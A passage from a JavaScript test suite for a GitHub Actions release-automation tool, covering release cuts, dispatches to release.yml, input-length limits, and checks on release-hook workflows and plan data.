        [
          [
            ciRun(5, head, "completed", "success", "Lint"),
            ciRun(4, head, "completed", "failure"),
            ciRun(3, head, "completed", "success"),
          ],
        ],
        /CI ended failure for .*runs\/4\)/,
      ],
    ]) {
      const cut = dispatched(pages);
      assert.deepEqual(cut.outputs, {});
      assert.match(cut.stdout, said);
      assert.equal(repo.at("main"), head);
      assert.equal(hasRef(repo, inFlightRef), false);
    }
    // A full first page of other workflows' runs, and CI's on the second.
    const cut = dispatched([
      Array.from({ length: 100 }, (_, index) =>
        ciRun(200 - index, head, "completed", "success", "Lint"),
      ),
      [
        ciRun(7, head, "completed", "success"),
        ciRun(6, head, "completed", "failure"),
      ],
    ]);
    assert.match(cut.stdout, /CI succeeded for .*runs\/7/);
    assert.equal(cut.outputs.release, "1.0.1");
    assert.equal(repo.at("main^1"), head);
    assert.equal(repo.at(inFlightRef), repo.at("main"));
  });

  test("a dispatch sent before the default branch moved cuts the tip its job checks out", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    // The tip when the release before it ended and sent the dispatch.
    const sent = repo.at("main");
    repo.change("app", "minor", "Add a feature.");
    const tip = repo.at("main");
    // The job checks out the default branch when it starts, as the rendered
    // checkout's ref says, and only the tip's CI run is listed.
    const gh = fakeGh(repo, { runs: [ciRun(21, tip, "completed", "success")] });
    const cut = repo.cut("direct", {
      directory: repo.checkout("main"),
      env: {
        ...gh.env,
        GITHUB_EVENT_NAME: "workflow_dispatch",
        CI_WORKFLOW: "CI",
      },
    });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    const asked = readFileSync(gh.files.log, "utf8");
    assert.ok(asked.includes(`head_sha=${tip}`), asked);
    assert.equal(asked.includes(sent), false, asked);
    assert.equal(cut.outputs.release, "1.1.0");
    assert.equal(repo.at("main^1"), tip);
  });

  test("a dispatched rerun recovers its cut from the commit its record names, before it reads CI", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    const checkout = repo.at("main");
    const lost = loseAtomicPushResponse(repo);
    const dispatched = (directory, env, runs) => {
      const gh = fakeGh(repo, { runs });
      const cut = repo.cut("direct", {
        directory,
        env: {
          ...env,
          ...gh.env,
          PATH: `${gh.bin}:${env.PATH ?? process.env.PATH}`,
          GITHUB_EVENT_NAME: "workflow_dispatch",
          CI_WORKFLOW: "CI",
          GITHUB_RUN_ID: "5008",
        },
      });
      return { cut, asked: readFileSync(gh.files.log, "utf8") };
    };
    const first = dispatched(repo.checkout(), lost, [
      ciRun(31, checkout, "completed", "success"),
    ]);
    assert.equal(first.cut.status, 1, first.cut.stdout + first.cut.stderr);
    const landed = repo.at("main");
    assert.equal(repo.at("main^1"), checkout);
    assert.equal(repo.at(inFlightRef), landed);
    const record = cutRecordRef("5008");
    assert.equal(
      recordMessage(repo, record).split("\n").at(-1),
      `${landed} ${checkout}`,
    );

    // Its own landed push moved the tip and started no CI, and a change with
    // an intent landed after it, so only the recorded checkout validates.
    repo.change("app", "minor", "Add a feature.");
    const again = dispatched(
      repo.checkout("main"),
      { GITHUB_RUN_ATTEMPT: "2", AFTER_APPLY: "exit 99" },
      [],
    );
    assert.equal(again.cut.status, 0, again.cut.stdout + again.cut.stderr);
    assert.equal(again.asked, "");
    assert.equal(again.cut.outputs.release, "1.0.1");
    assert.equal(again.cut.outputs["cut-record"], repo.at(record));
    assert.deepEqual(JSON.parse(again.cut.outputs.plan).units, [
      { id: "app", version: "1.0.1", tag: "1.0.1" },
    ]);
  });

  test("the queued runs for an older commit and the tip cut the tip once, in either order", () => {
    const setup = () => {
      const repo = standaloneRepository();
      repo.change("app", "patch", "Fix the app.");
      const older = repo.checkout();
      repo.change("app", "minor", "Add a feature.");
      return { repo, older, tip: repo.at("main") };
    };

    // CI for the older commit ended after CI for the tip, so the older
    // commit's run waits behind the tip's.
    {
      const { repo, older, tip } = setup();
      const cut = repo.cut("direct", { directory: repo.checkout(tip) });
      assert.equal(cut.status, 0, cut.stdout + cut.stderr);
      assert.equal(cut.outputs.release, "1.1.0");
      const released = repo.at("main");
      assert.equal(repo.at("main^1"), tip);
      const summary = summaryFile(repo, "late");
      const late = repo.cut("direct", {
        directory: older,
        env: { GITHUB_STEP_SUMMARY: summary },
      });
      assert.equal(late.status, 0, late.stdout + late.stderr);
      assert.deepEqual(late.outputs, {});
      assert.match(
        readFileSync(summary, "utf8"),
        /The release 1\.1\.0 is in flight/,
      );
      assert.equal(repo.at("main"), released);
      assert.deepEqual(repo.tagsAt("main"), ["1.1.0"]);
    }

    // CI for the older commit ended first, so its run comes first.
    {
      const { repo, older, tip } = setup();
      const stale = repo.cut("direct", { directory: older });
      assert.equal(stale.status, 0, stale.stdout + stale.stderr);
      assert.deepEqual(stale.outputs, {});
      assert.match(
        stale.stdout,
        /has moved on from .* to .*; the run for its newer commit cuts instead\./,
      );
      assert.equal(repo.at("main"), tip);
      assert.equal(hasRef(repo, inFlightRef), false);
      const cut = repo.cut("direct", { directory: repo.checkout(tip) });
      assert.equal(cut.status, 0, cut.stdout + cut.stderr);
      assert.equal(cut.outputs.release, "1.1.0");
      assert.equal(repo.at("main^1"), tip);
    }
  });

  test("tags a release whose dispatch inputs are 65,535 characters, and refuses one of 65,536", () => {
    const repo = standaloneRepository();
    const planPath = ".github/intentional/plan.json";
    const data = JSON.parse(readFileSync(join(repo.seed, planPath), "utf8"));
    // Each character of the note adds one character to the inputs.
    const padded = (length) => {
      data.targets["github-release"].consumer_path = {
        note: "x".repeat(length),
      };
      return { [planPath]: `${JSON.stringify(data, null, 2)}\n` };
    };
    let cuts = 0;
    const cut = () => {
      cuts += 1;
      const summary = summaryFile(repo, `inputs-${cuts}`);
      const result = repo.cut("direct", {
        env: { GITHUB_RUN_ID: `600${cuts}`, GITHUB_STEP_SUMMARY: summary },
      });
      return { ...result, summary: readFileSync(summary, "utf8") };
    };
    const refusedAt = (result) => {
      assert.equal(result.status, 1, result.stdout + result.stderr);
      assert.deepEqual(result.outputs, {});
      assert.match(result.summary, /This cut tags nothing/);
      return Number(
        result.summary.match(
          /The inputs of release\.yml's dispatch for 1\.0\.1 would be (\d+) characters, and GitHub accepts at most 65535\./,
        )[1],
      );
    };
    repo.change("app", "patch", "Fix the app.", padded(70000));
    const main = repo.at("main");
    const probe = refusedAt(cut());
    assert.equal(repo.at("main"), main);
    assert.deepEqual(repo.tagsAt("main"), []);
    assert.equal(hasRef(repo, inFlightRef), false);
    assert.equal(hasRef(repo, cutRecordRef("6001")), false);

    repo.change(
      null,
      null,
      "Pad the plan one past.",
      padded(70000 - (probe - 65536)),
    );
    assert.equal(refusedAt(cut()), 65536);
    assert.deepEqual(repo.tagsAt("main"), []);

    repo.change(
      null,
      null,
      "Pad the plan to the limit.",
      padded(70000 - (probe - 65535)),
    );
    const accepted = cut();
    assert.equal(accepted.status, 0, accepted.stdout + accepted.stderr);
    assert.equal(accepted.outputs.release, "1.0.1");
    const { release, plan } = accepted.outputs;
    assert.equal(JSON.stringify({ release, plan }).length, 65535);
    // The plan is far shorter than the limit even one character longer, so
    // only the escaped inputs reach it.
    assert.ok(plan.length + 1 < 65535 - 50, `${plan.length}`);
    assert.deepEqual(repo.tagsAt(inFlightRef), ["1.0.1"]);
  });

  test("on the release pull request route, keeps the candidate marker and tags the landed commit with the mark", () => {
    const repo = standaloneRepository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    const candidate = repo.cut("pull-request");
    assert.equal(candidate.status, 0, candidate.stdout + candidate.stderr);
    assert.equal(candidate.outputs["pull-request"], "true");
    const marker = repo.at(markerRef);
    assert.equal(marker, repo.at(nextRef));
    const landed = landCandidate(repo);
    const checkout = repo.at("main");
    const cut = repo.cut("pull-request", { env: { GITHUB_RUN_ID: "5007" } });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    const tagged = repo.at("refs/tags/1.0.1^{}");
    assert.equal(landed, checkout);
    assert.equal(repo.at(inFlightRef), tagged);
    assert.equal(hasRef(repo, markerRef), false);
    assert.equal(cut.outputs.release, "1.0.1");
    assert.equal(
      recordMessage(repo, cutRecordRef("5007")).split("\n").at(-1),
      `${tagged} ${checkout} ${marker}`,
    );
  });
});

describe("the standalone start", () => {
  const cutRelease = (runId) => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    const cut = repo.cut("direct", { env: { GITHUB_RUN_ID: runId } });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    return { repo, cut };
  };

  test("dispatches release.yml at the dispatch tag with release and plan, links the run and deletes the cut record", () => {
    const { repo, cut } = cutRelease("6001");
    const gh = fakeGh(repo, {
      reply: {
        workflow_run_id: 9123,
        run_url: "https://api.github.com/repos/example/app/actions/runs/9123",
        html_url: "https://github.com/example/app/actions/runs/9123",
      },
    });
    const started = startRelease(repo, cut, "6001", gh);
    assert.equal(started.status, 0, started.stdout + started.stderr);
    assert.match(
      readFileSync(gh.files.log, "utf8"),
      /^api --method POST --header X-GitHub-Api-Version: 2026-03-10 repos\/example\/app\/actions\/workflows\/release\.yml\/dispatches --input -$/m,
    );
    assert.deepEqual(JSON.parse(readFileSync(gh.files.body, "utf8")), {
      ref: "refs/tags/1.0.1",
      inputs: { release: "1.0.1", plan: cut.outputs.plan },
      return_run_details: true,
    });
    assert.match(
      started.summary,
      /Started the release 1\.0\.1: https:\/\/github\.com\/example\/app\/actions\/runs\/9123/,
    );
    assert.equal(hasRef(repo, cutRecordRef("6001")), false);
    assert.deepEqual(repo.tagsAt(inFlightRef), ["1.0.1"]);
  });

  test("starts a run of release.yml whose claim job takes the release the cut tagged", () => {
    const { repo, cut } = cutRelease("6010");
    const gh = fakeGh(repo, { reply: { workflow_run_id: 9130 } });
    const started = startRelease(repo, cut, "6010", gh);
    assert.equal(started.status, 0, started.stdout + started.stderr);
    const dispatch = JSON.parse(readFileSync(gh.files.body, "utf8"));
    // The dispatch sends exactly the inputs release.yml declares.
    const declared = readYaml(
      join(repo.checkout(), ".github/workflows/release.yml"),
      ".on.workflow_dispatch.inputs",
    );
    assert.deepEqual(
      Object.keys(dispatch.inputs).sort(),
      Object.keys(declared).sort(),
    );
    // The run's claim job, at the ref and commit the dispatch names, with the
    // inputs it sends.
    const tag = dispatch.ref.replace(/^refs\/tags\//, "");
    const commit = repo.at(`${dispatch.ref}^{commit}`);
    const output = summaryFile(repo, "claim-output");
    const claimed = run(
      "bash",
      [
        ".github/actions/intentional-release/release/claim.sh",
        dispatch.inputs.release,
        dispatch.inputs.plan,
      ],
      {
        cwd: repo.checkout(tag),
        env: {
          GITHUB_REF: dispatch.ref,
          GITHUB_SHA: commit,
          GITHUB_RUN_ID: "9130",
          GITHUB_REPOSITORY: "example/app",
          GITHUB_OUTPUT: output,
          GITHUB_STEP_SUMMARY: summaryFile(repo, "claim-summary"),
          GH_TOKEN: "token",
        },
      },
    );
    assert.equal(claimed.status, 0, claimed.stdout + claimed.stderr);
    assert.equal(
      readFileSync(output, "utf8"),
      `tags=${JSON.stringify({ app: tag })}\nclaimed=true\n`,
    );
    assert.ok(hasRef(repo, claimRef(commit)));
    assert.equal(repo.at(inFlightRef), commit);
    // A cut while the release is in flight names the run that claimed it.
    repo.change("app", "minor", "Add a feature.");
    const held = summaryFile(repo, "held");
    const again = repo.cut("direct", {
      env: { GITHUB_REPOSITORY: "example/app", GITHUB_STEP_SUMMARY: held },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.match(
      readFileSync(held, "utf8"),
      /Its run is https:\/\/github\.com\/example\/app\/actions\/runs\/9130\./,
    );
  });

  test("fails and keeps the cut record, naming it, when the dispatch fails", () => {
    const { repo, cut } = cutRelease("6002");
    const gh = fakeGh(repo, { fail: "HTTP 500" });
    const started = startRelease(repo, cut, "6002", gh);
    assert.equal(started.status, 1, started.stdout + started.stderr);
    assert.match(started.summary, /Could not start release\.yml for 1\.0\.1/);
    assert.match(started.summary, /Re-run failed jobs/);
    assert.ok(
      started.summary.includes(
        "git push origin :refs/intentional-release/cut/6002",
      ),
      started.summary,
    );
    assert.equal(repo.at(cutRecordRef("6002")), cut.outputs["cut-record"]);
  });

  test("fails and keeps the cut record, naming it, when the dispatch's reply names no run", () => {
    for (const [reply, runId] of [
      ["", "6101"],
      ["<html>not JSON</html>", "6102"],
      ['{"run_url":"https://api.github.com/x"}', "6103"],
      ['{"workflow_run_id":"9125"}', "6104"],
    ]) {
      const { repo, cut } = cutRelease(runId);
      const started = startRelease(repo, cut, runId, fakeGh(repo, { reply }));
      assert.equal(started.status, 1, started.stdout + started.stderr);
      assert.match(
        started.summary,
        /The dispatch of release\.yml for 1\.0\.1 returned no run ID/,
      );
      assert.match(started.summary, /Re-run failed jobs/);
      assert.ok(
        started.summary.includes(
          `git push origin :refs/intentional-release/cut/${runId}`,
        ),
        started.summary,
      );
      assert.equal(repo.at(cutRecordRef(runId)), cut.outputs["cut-record"]);
    }
  });

  test("warns and names the cut record it could not delete once the run started", () => {
    const { repo, cut } = cutRelease("6003");
    // Another write moved the record since the cut, so the lease refuses.
    ok("git", ["update-ref", cutRecordRef("6003"), repo.at(inFlightRef)], {
      cwd: repo.origin,
    });
    const gh = fakeGh(repo, { reply: { workflow_run_id: 9124 } });
    const started = startRelease(repo, cut, "6003", gh);
    assert.equal(started.status, 0, started.stdout + started.stderr);
    assert.match(
      started.stdout,
      /::warning::Could not delete refs\/intentional-release\/cut\/6003\./,
    );
    assert.ok(
      started.summary.includes(
        "remove it with: git push origin :refs/intentional-release/cut/6003",
      ),
      started.summary,
    );
    assert.equal(hasRef(repo, cutRecordRef("6003")), true);
  });
});

// A repository's own docs workflow, as a release hook's workflow and with
// each of the problems the hook check refuses.
const docsWorkflow = (on) =>
  `name: Publish docs
on:
${on}
permissions: {}
jobs:
  publish:
    name: Publish to the docs site
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - run: echo "Publishing the docs at $GITHUB_REF_NAME"
`;
const callable = docsWorkflow("  workflow_call:\n  workflow_dispatch:");
const docsHook = "docs publish-docs.yml app-docs follows=github-release";
const pageHook = "product-page publish-docs.yml app follows=github-release";

// Runs hooks.sh on a directory holding the plan data and the workflows given,
// and returns its exit status, errors, warnings and the job summary.
let checks = 0;
const checkHooks = (
  { hooks = {}, wrappers = {}, workflows = {}, level = "tracked" },
  phase = "landed",
) => {
  checks += 1;
  const directory = mkdtempSync(join(scratch, `hooks-${checks}-`));
  mkdirSync(join(directory, ".github/intentional"), { recursive: true });
  mkdirSync(join(directory, ".github/workflows"));
  writeFileSync(
    join(directory, ".github/intentional/plan.json"),
    JSON.stringify({ level, hooks }),
  );
  for (const [name, uses] of Object.entries(wrappers)) {
    writeFileSync(
      join(directory, `.github/workflows/run-${name}.yml`),
      `name: Release hook ${name}\non: workflow_dispatch\njobs:\n  hook:\n    uses: ${uses}\n    secrets: inherit\n`,
    );
  }
  for (const [file, content] of Object.entries(workflows)) {
    writeFileSync(join(directory, ".github/workflows", file), content);
  }
  const summary = join(directory, "summary.md");
  const refusals = join(directory, "refusals.md");
  const result = run(
    "bash",
    [
      join(
        template,
        "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/hooks.sh",
      ),
      directory,
      phase,
    ],
    { env: { GITHUB_STEP_SUMMARY: summary, HOOKS_REFUSALS: refusals } },
  );
  const lines = (prefix) =>
    result.stdout.split("\n").filter((line) => line.startsWith(prefix));
  return {
    status: result.status,
    errors: lines("::error "),
    warnings: lines("::warning "),
    summary: existsSync(summary) ? readFileSync(summary, "utf8") : "",
    refusals: existsSync(refusals) ? readFileSync(refusals, "utf8") : "",
  };
};
// Plan data that is not exactly one JSON object: jq reads an empty or
// whitespace-only file as no value, and reads two values one after another.
const plansFromCommits = [
  ["", "an empty file"],
  [" \n\t\n", "whitespace only"],
  ['{"level":"tracked"}\n{"level":"tracked"}\n', "two values"],
];
const unreadablePlans = [
  ...plansFromCommits,
  ["null\n", "null"],
  ["[]\n", "an array"],
  ["{ not json", "not JSON"],
];
const docsHookAt = (on) => ({
  hooks: { docs: { release_unit: "app-docs", follows: [] } },
  wrappers: { docs: "./.github/workflows/publish-docs.yml" },
  workflows: { "publish-docs.yml": docsWorkflow(on) },
});

describe("the hook check before a release is tagged", () => {
  test("warns of each workflow that starts on a tag push, a tag's creation or a GitHub Release and is not a hook", () => {
    const tagStarted = {
      "bare-push.yml": "  push",
      "event-list.yml": null,
      "tags.yml": "  push:\n    tags: ['v*']",
      "tags-ignore.yml": "  push:\n    tags-ignore: ['v*']",
      "branches-and-tags-ignore.yml":
        "  push:\n    branches: [main]\n    tags-ignore: ['v*']",
      "paths-only.yml": "  push:\n    paths: ['docs/**']",
      "create.yml": "  create:",
    };
    const workflows = Object.fromEntries(
      Object.entries(tagStarted).map(([file, on]) => [
        file,
        on === null
          ? docsWorkflow("  [push, pull_request]").replace("on:\n  [", "on: [")
          : docsWorkflow(on),
      ]),
    );
    workflows["release.yml"] = docsWorkflow(
      "  release:\n    types: [published]",
    );
    workflows["branch-push.yml"] = docsWorkflow(
      "  push:\n    branches: [main]",
    );
    workflows["pull-request.yml"] = docsWorkflow("  pull_request:");
    workflows["dispatch.yml"] = docsWorkflow("  workflow_dispatch:");
    const check = checkHooks({ workflows });
    assert.equal(check.status, 0, check.errors.join("\n"));
    assert.deepEqual(check.errors, []);
    const warned = (pattern) =>
      check.warnings
        .filter((line) => pattern.test(line))
        .map((line) => line.match(/file=\.github\/workflows\/([^:]+)::/)[1])
        .sort();
    assert.deepEqual(
      warned(/starts on a tag push or a tag's creation/),
      Object.keys(tagStarted).sort(),
    );
    assert.deepEqual(warned(/starts on a GitHub Release/), ["release.yml"]);
    for (const line of check.warnings) {
      assert.match(
        line,
        /A workflow meant to run for each release is a release hook/,
      );
    }
    assert.match(
      check.warnings.find((line) => line.includes("tags.yml")),
      /At the Tracked level the chain's tags start no workflow/,
    );
    assert.match(
      check.warnings.find((line) => line.includes("release.yml")),
      /start no workflow at any level/,
    );
    assert.equal(
      check.summary.split("\n").filter((line) => line.startsWith("- ")).length,
      check.warnings.length,
    );
  });

  test("says a tag-started workflow starts outside the release at the Proven level", () => {
    const check = checkHooks({
      level: "proven",
      workflows: { "tags.yml": docsWorkflow("  push:\n    tags: ['v*']") },
    });
    assert.equal(check.status, 0);
    assert.match(
      check.warnings[0],
      /At the Proven level the release authority's push of a tag starts it when its filter matches the tag, outside the release/,
    );
  });

  test("passes a hook's workflow that is callable and starts on no tag or GitHub Release", () => {
    const check = checkHooks(
      docsHookAt(
        "  workflow_call:\n    inputs:\n      ref:\n        type: string\n  workflow_dispatch:\n  push:\n    branches: [main]",
      ),
    );
    assert.equal(check.status, 0, check.errors.join("\n"));
    assert.deepEqual(check.errors, []);
    assert.deepEqual(check.warnings, []);
  });

  test("refuses a hook's workflow that is not callable, needs an input, or starts on a tag or a GitHub Release", () => {
    for (const [on, problem] of [
      ["  workflow_dispatch:", /does not declare workflow_call/],
      [
        "  workflow_call:\n    inputs:\n      ref:\n        required: true\n        type: string",
        /declares required workflow_call inputs: ref/,
      ],
      ["  workflow_call:\n  push:\n    tags: ['v*']", /starts on a tag push/],
      ["  workflow_call:\n  push:", /starts on a tag push/],
      ["  workflow_call:\n  create:", /starts on create/],
      [
        "  workflow_call:\n  release:\n    types: [published]",
        /starts on a GitHub Release/,
      ],
    ]) {
      const check = checkHooks(docsHookAt(on));
      assert.equal(check.status, 1, on);
      assert.ok(
        check.errors.some((line) => problem.test(line)),
        `${on}: ${check.errors.join("\n")}`,
      );
      assert.match(check.refusals, problem, on);
      // A hook's own workflow is refused, not warned of.
      assert.deepEqual(check.warnings, [], on);
    }
  });

  test("refuses a hook whose run workflow or workflow is missing", () => {
    const noWrapper = checkHooks({
      hooks: { docs: { release_unit: "app-docs", follows: [] } },
    });
    assert.equal(noWrapper.status, 1);
    assert.match(
      noWrapper.errors[0],
      /has no workflow \.github\/workflows\/run-docs\.yml/,
    );
    const noWorkflow = checkHooks({
      hooks: { docs: { release_unit: "app-docs", follows: [] } },
      wrappers: { docs: "./.github/workflows/publish-docs.yml" },
    });
    assert.equal(noWorkflow.status, 1);
    assert.match(
      noWorkflow.errors[0],
      /runs \.github\/workflows\/publish-docs\.yml, which does not exist/,
    );
    const elsewhere = checkHooks({
      hooks: { docs: { release_unit: "app-docs", follows: [] } },
      wrappers: { docs: "example/docs/.github/workflows/publish.yml@main" },
    });
    assert.equal(elsewhere.status, 1);
    assert.match(elsewhere.errors[0], /not a workflow of this repository/);
  });

  test("warns of a workflow that is not a hook and cannot be read, and goes on", () => {
    const unreadable = "name: Broken\non: [push,\njobs: {\n";
    for (const configured of [{}, docsHookAt("  workflow_call:")]) {
      const check = checkHooks({
        ...configured,
        workflows: {
          ...(configured.workflows ?? {}),
          "broken.yml": unreadable,
        },
      });
      assert.equal(check.status, 0, check.errors.join("\n"));
      assert.deepEqual(check.errors, []);
      assert.equal(check.warnings.length, 1);
      assert.match(
        check.warnings[0],
        /file=\.github\/workflows\/broken\.yml::\.github\/workflows\/broken\.yml cannot be read as YAML.*so the cut goes on/,
      );
    }
  });

  test("refuses, by name, a hook's workflow, its run workflow or the plan data that cannot be read", () => {
    const unreadable = "name: Broken\non: [push,\njobs: {\n";
    const hooked = checkHooks({
      ...docsHookAt("  workflow_call:"),
      workflows: { "publish-docs.yml": unreadable },
    });
    assert.equal(hooked.status, 1);
    assert.match(
      hooked.errors[0],
      /cannot read \.github\/workflows\/publish-docs\.yml, the workflow of the release hook docs, as YAML/,
    );
    assert.match(hooked.refusals, /publish-docs\.yml/);

    const wrapper = checkHooks(docsHookAt("  workflow_call:"));
    const broken = checkHooks({
      hooks: { docs: { release_unit: "app-docs", follows: [] } },
      wrappers: { docs: "[unfinished" },
      workflows: { "publish-docs.yml": callable },
    });
    assert.equal(wrapper.status, 0);
    assert.equal(broken.status, 1);
    assert.match(
      broken.errors[0],
      /cannot read \.github\/workflows\/run-docs\.yml as YAML/,
    );

    const plan = checkHooks({ workflows: { "publish-docs.yml": callable } });
    assert.equal(plan.status, 0);
    const directory = mkdtempSync(join(scratch, "hooks-plan-"));
    mkdirSync(join(directory, ".github/intentional"), { recursive: true });
    mkdirSync(join(directory, ".github/workflows"));
    writeFileSync(
      join(directory, ".github/intentional/plan.json"),
      "{ not json",
    );
    const unreadablePlan = run("bash", [
      join(
        template,
        "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/hooks.sh",
      ),
      directory,
      "direct",
    ]);
    assert.equal(unreadablePlan.status, 1);
    assert.match(
      unreadablePlan.stdout,
      /cannot read \.github\/intentional\/plan\.json as one JSON object/,
    );
  });

  test("refuses plan data that is not exactly one JSON object", () => {
    for (const [content, shape] of unreadablePlans) {
      const directory = mkdtempSync(join(scratch, "hooks-plan-shape-"));
      mkdirSync(join(directory, ".github/intentional"), { recursive: true });
      mkdirSync(join(directory, ".github/workflows"));
      writeFileSync(join(directory, ".github/intentional/plan.json"), content);
      for (const phase of ["direct", "candidate", "landed"]) {
        const check = run("bash", [
          join(
            template,
            "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/hooks.sh",
          ),
          directory,
          phase,
        ]);
        assert.equal(check.status, 1, `${shape}, ${phase}`);
        assert.match(
          check.stdout,
          /::error file=\.github\/intentional\/plan\.json::version\.yml cannot read \.github\/intentional\/plan\.json as one JSON object/,
          `${shape}, ${phase}`,
        );
      }
    }
  });

  test("says how each phase's refusal is fixed", () => {
    const broken = docsHookAt("  workflow_dispatch:");
    assert.match(
      checkHooks(broken, "direct").errors[0],
      /Fix it on the default branch: the next cut applies the pending intents again/,
    );
    assert.match(
      checkHooks(broken, "candidate").errors[0],
      /Fix it before you merge the release pull request/,
    );
    assert.match(
      checkHooks(broken, "landed").errors[0],
      /land the fix with an intent for a release unit this release carries/,
    );
  });
});

describe("the cut with release hooks", () => {
  test("names in the plan only the hooks of the release units the release carries", () => {
    const repo = repository({
      hooks: [docsHook, pageHook],
      workflows: { "publish-docs.yml": callable },
    });
    repo.change("app-docs", "patch", "Fix the docs.");
    const docsOnly = repo.cut("direct");
    assert.equal(docsOnly.status, 0, docsOnly.stdout + docsOnly.stderr);
    const plan = releaseStarted(docsOnly.outputs);
    // The GitHub Release publishes app, so a docs-only release has none, and
    // docs follows no target.
    assert.deepEqual(plan.hooks, {
      docs: { release_unit: "app-docs", follows: [] },
    });
    assert.equal(plan.workflows["ran:docs"], "run-docs.yml");
    assert.equal(plan.workflows["ran:product-page"], undefined);

    repo.change("app", "minor", "Add a feature.");
    const appOnly = repo.cut("direct");
    assert.equal(appOnly.status, 0, appOnly.stdout + appOnly.stderr);
    assert.deepEqual(releaseStarted(appOnly.outputs).hooks, {
      "product-page": { release_unit: "app", follows: ["github-release"] },
    });

    // A release of both units keeps docs behind the GitHub Release.
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "patch", "Fix the docs again.");
    const both = repo.cut("direct");
    assert.equal(both.status, 0, both.stdout + both.stderr);
    const bothPlan = releaseStarted(both.outputs);
    assert.deepEqual(bothPlan.hooks, {
      docs: { release_unit: "app-docs", follows: ["github-release"] },
      "product-page": { release_unit: "app", follows: ["github-release"] },
    });
  });

  test("on the default branch route, lands nothing while a hook is refused, and tags once it is fixed", () => {
    const repo = repository({
      hooks: [docsHook],
      workflows: {
        "publish-docs.yml": docsWorkflow(
          "  workflow_call:\n  push:\n    tags: ['app-docs@*']",
        ),
      },
    });
    repo.change("app", "minor", "Add a feature.");
    const main = repo.at("main");
    const refused = repo.cut("direct");
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.match(refused.stdout, /starts on a tag push/);
    assert.equal(repo.at("main"), main);
    assert.deepEqual(repo.tagsAt("main"), []);
    assert.equal(refused.outputs.release, undefined);

    repo.change(null, null, "ci: let run-docs.yml call the docs workflow", {
      ".github/workflows/publish-docs.yml": callable,
    });
    const fixed = repo.cut("direct");
    assert.equal(fixed.status, 0, fixed.stdout + fixed.stderr);
    assert.deepEqual(repo.tagsAt("main"), ["1.1.0"]);
    assert.equal(fixed.outputs.release, "1.1.0");
  });

  test("on the default branch route, releases although a workflow that is not a hook cannot be read", () => {
    const repo = repository({
      workflows: { "broken.yml": "name: Broken\non: [push,\njobs: {\n" },
    });
    repo.change("app", "minor", "Add a feature.");
    const cut = repo.cut("direct");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.deepEqual(repo.tagsAt("main"), ["1.1.0"]);
    assert.match(cut.stdout, /broken\.yml cannot be read as YAML/);
  });

  test("on the default branch route, lands nothing while the plan data is not one JSON object", () => {
    for (const [content, shape] of plansFromCommits) {
      const repo = repository({
        hooks: [docsHook],
        workflows: { "publish-docs.yml": callable },
      });
      repo.change("app", "minor", "Add a feature.");
      repo.change(null, null, "chore: break the plan data", {
        ".github/intentional/plan.json": content,
      });
      const main = repo.at("main");
      const cut = repo.cut("direct");
      assert.equal(cut.status, 1, `${shape}: ${cut.stdout}${cut.stderr}`);
      assert.match(
        cut.stdout,
        /cannot read \.github\/intentional\/plan\.json as one JSON object/,
        shape,
      );
      assert.equal(repo.at("main"), main, shape);
      assert.deepEqual(repo.tagsAt("main"), [], shape);
    }
  });

  test("on the release pull request route, names plan data that is not one JSON object on the release pull request, and tags nothing once it lands", () => {
    for (const [content, shape] of plansFromCommits) {
      const repo = repository({
        requiresPullRequests: true,
        hooks: [docsHook],
        workflows: { "publish-docs.yml": callable },
      });
      repo.change("app", "minor", "Add a feature.");
      repo.change(null, null, "chore: break the plan data", {
        ".github/intentional/plan.json": content,
      });
      const candidate = repo.cut("pull-request");
      assert.equal(candidate.status, 0, `${shape}: ${candidate.stderr}`);
      assert.equal(candidate.outputs["hooks-refused"], "true", shape);
      assert.match(
        readFileSync(candidate.outputs["pull-request-body"], "utf8"),
        /> - `\.github\/intentional\/plan\.json`: version\.yml cannot read \.github\/intentional\/plan\.json as one JSON object/,
        shape,
      );

      const merge = repo.checkout();
      ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
        cwd: merge,
      });
      ok(
        "git",
        [
          "merge",
          "--quiet",
          "--no-ff",
          "FETCH_HEAD",
          "-m",
          "Merge intentional-release/next",
        ],
        { cwd: merge },
      );
      ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: merge });
      const landed = repo.cut("pull-request");
      assert.equal(landed.status, 1, `${shape}: ${landed.stdout}`);
      assert.match(
        landed.stdout,
        /cannot read \.github\/intentional\/plan\.json as one JSON object/,
        shape,
      );
      assert.deepEqual(repo.tagsAt("main"), [], shape);
    }
  });

  test("on the release pull request route, names an unreadable hook workflow on the release pull request, and never leaves the warning empty", () => {
    const repo = repository({
      requiresPullRequests: true,
      hooks: [docsHook],
      workflows: { "publish-docs.yml": "name: Docs\non: [workflow_call,\n" },
    });
    repo.change("app", "minor", "Add a feature.");
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs["hooks-refused"], "true");
    assert.match(
      readFileSync(cut.outputs["pull-request-body"], "utf8"),
      /> - `\.github\/workflows\/publish-docs\.yml`: version\.yml cannot read/,
    );

    // A check that fails without naming a problem still names one.
    repo.change("app", "patch", "Fix the app.");
    const directory = repo.checkout();
    writeFileSync(
      join(directory, ".github/actions/intentional-release/cut/hooks.sh"),
      "exit 1\n",
    );
    const silent = repo.cut("pull-request", { directory });
    assert.equal(silent.status, 0, silent.stdout + silent.stderr);
    assert.equal(silent.outputs["hooks-refused"], "true");
    assert.match(
      readFileSync(silent.outputs["pull-request-body"], "utf8"),
      /> - The release hook check failed without naming a problem\./,
    );
  });

  test("on the release pull request route, flags a refused hook on the release pull request without blocking it", () => {
    const repo = repository({
      requiresPullRequests: true,
      hooks: [docsHook],
